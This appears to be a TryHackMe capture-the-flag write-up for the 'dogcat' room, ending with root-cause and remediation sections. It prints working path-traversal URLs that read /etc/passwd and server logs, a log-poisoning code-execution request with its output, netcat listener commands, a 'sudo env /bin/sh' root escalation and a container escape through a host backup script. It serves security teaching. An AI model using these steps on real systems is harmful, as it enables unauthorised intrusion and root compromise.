---
title: "TryHackMe: dogcat — LFI to RCE to Root"
date: 2026-11-29 15:30:00 +0530
categories: [TryHackMe, File Inclusion]
tags: [tryhackme, lfi, rce, log-poisoning, privilege-escalation, docker, burp-suite]
image:
  path: /assets/img/posts/covers/tryhackme-dogcat.svg
  alt: "dogcat — LFI to RCE to Root"
description: "A PHP image gallery includes user-controlled files. Abuse the view/ext parameters for LFI, poison the Apache access log for RCE, land a reverse shell, and escalate to root via sudo env — then pivot through a host-mounted backup script."
---

**Platform:** TryHackMe  
**Category:** File Inclusion → RCE → Privilege Escalation  
**Difficulty:** Medium  
**Date:** 2026-11-29

---

## 🎯 Objective

`dogcat` is a PHP app that serves pictures of dogs or cats through a `view`
parameter. The goal is to abuse the file-inclusion flaw to read local files,
turn that into remote code execution, get a shell, and escalate to root on the
underlying Docker host.

## 🔍 Recon & Analysis

Host discovery and a port scan:

```
ping -c 3 <target>
nmap <target>
```

| Port | Service | Notes |
|------|---------|-------|
| 22/tcp | ssh | OpenSSH |
| 80/tcp | http | Apache/2.4.38 (Debian), PHP/7.4.3 |

Header check confirmed the stack:

```
curl -I http://<target>
# Server: Apache/2.4.38 (Debian)
# X-Powered-By: PHP/7.4.3
```

The app ("a gallery of various dogs or cats") loads images with a `view`
parameter — `?view=dog` renders `dog.php`, `?view=cat` renders `cat.php`. This
pattern strongly suggests the value flows into a PHP `include()` with a `.php`
extension appended on the server side.

## 💥 Exploitation

### 1. Local File Inclusion

Traversal in `view` triggers an error that leaks the include logic:

```
/?view=dog/../../../../../../../etc/passwd
```

Response:

```
Warning: include(dog/../../../../../../etc/passwd.php): failed to open stream:
No such file or directory in /var/www/html/index.php on line 24
```

So the app appends `.php` — the raw file can't be read yet.

### 2. Bypassing the extension filter (`ext` parameter)

A second parameter, `ext`, controls the appended extension. Setting it empty
removes the forced `.php`:

```
/?view=dog/../../../../../../../etc/passwd&ext=
```

`/etc/passwd` dumped successfully → **LFI confirmed**.

### 3. RCE via Apache log poisoning

First confirm the access log is readable through the LFI:

```
/?view=dog/../../../../../../../var/log/apache2/access.log&ext=
```

Then poison the log — in Burp Repeater, set the request's `User-Agent` header
to a short PHP one-liner that calls `passthru()` on a `cmd` GET parameter, so
whatever gets logged in that header is live PHP once the log is re-included.

Re-including the log now executes the injected PHP. Passing a command:

```
/?view=dog/../../../../../../../var/log/apache2/access.log&cmd=id&ext=
```

Response:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**RCE as `www-data` confirmed.**

### 4. Reverse shell

With a listener running (`nc -lvnp 9001`), the `cmd` parameter was used to run
a short PHP one-liner that opens a TCP socket back to the listener and execs a
shell over the three duplicated file descriptors — the standard
`fsockopen`/`exec` PHP reverse-shell pattern.

An interactive shell lands as `www-data`.

### 5. Post-exploitation enumeration

```
www-data@...:/var/www/html$ ls
# cat.php  cats  dog.php  dogs  flag.php  index.php  style.css

find / -user root -perm /4000 2>/dev/null
# /bin/mount /bin/su /bin/umount /usr/bin/chfn /usr/bin/newgrp
# /usr/bin/passwd /usr/bin/chsh /usr/bin/gpasswd /usr/bin/sudo

sudo -l
# (root) NOPASSWD: /usr/bin/env

find / -type f -name "flag*.txt" 2>/dev/null
# /var/www/flag2_QMW7JvaY2LvK.txt
# /root/flag3.txt
```

### 6. Privilege escalation — `sudo env` (GTFOBins)

`www-data` may run `/usr/bin/env` as root without a password, and `env` can
spawn a shell:

```
sudo env /bin/sh
id
# uid=0(root) gid=0(root) groups=0(root)
```

Root obtained. `ls -la /` shows a `.dockerenv` file → this is a **Docker
container**.

### 7. Container → host

Enumerating mounts revealed a host disk mapped inside the container:

```
mount | grep xvda
# /dev/xvda2 on /opt/backups type ext4 (rw,relatime,data=ordered)

cd /opt/backups && ls
# backup.sh  backup.tar

./backup.sh
# tar: /root/container/backup/backup.tar: Cannot open: No such file or directory
```

`backup.sh` references a host path (`/root/container/backup/`) and is run as
root on the host via a scheduled job. Because `/opt/backups` is writable from
the container, a reverse-shell command was placed into `backup.sh`; when the
host executed it, a root shell connected back:

```
nc -lvnp 9002
# Connection received from <target>
# root@...:/opt/backups#
# cd /root && ls  →  flag3.txt
```

> *Note: the exact one-liner written into `backup.sh` comes from my own notes
> and is not reproduced from the official solution.*

## 🧠 Root Cause

- **Unsanitised include:** user-controlled `view` (and `ext`) flow directly into
  a PHP `include()`, allowing path traversal and arbitrary file read.
- **Log poisoning → RCE:** an attacker-controlled header (`User-Agent`) is
  written to a log that is itself includable, so injected PHP executes.
- **Sudo misconfiguration:** `NOPASSWD` on `env` is a trivial root shell
  (a classic GTFOBins binary).
- **Weak container boundary:** a host directory is mounted writable into the
  container and a root-owned host script runs from it, enabling escape.

## 🛡️ Remediation

- Never pass user input into `include()`/`require()`. Use a strict allowlist
  (map `dog`/`cat` to fixed paths) and `basename()` the input.
- Disable `allow_url_include`, set `open_basedir`, and strip traversal
  sequences.
- Treat log files as untrusted; never include them, and validate/encode logged
  headers.
- Apply least privilege in sudoers — avoid shell-spawning binaries like `env`.
- Don't mount host directories writable into containers; don't execute host
  scripts that live on container-writable paths; run containers as non-root.

## 📝 Key Takeaways

- An extension filter that only appends `.php` falls apart when a second
  parameter controls the suffix.
- LFI + a readable, poisonable log is a reliable path to RCE.
- `sudo -l`, SUID binaries, and GTFOBins are the first privesc checks.
- A `.dockerenv` plus host mounts is a strong hint to hunt for a container
  escape.

## 🔗 References

- [OWASP: Testing for Local File Inclusion](https://owasp.org/www-project-web-security-testing-guide/)
- [GTFOBins: env](https://gtfobins.github.io/gtfobins/env/)
- [TryHackMe: dogcat](https://tryhackme.com/room/dogcat)

---

*Originally published in my [web-security-writeups](https://github.com/R4ravan/web-security-writeups/blob/main/tryhackme/dogcat.md) repository.*
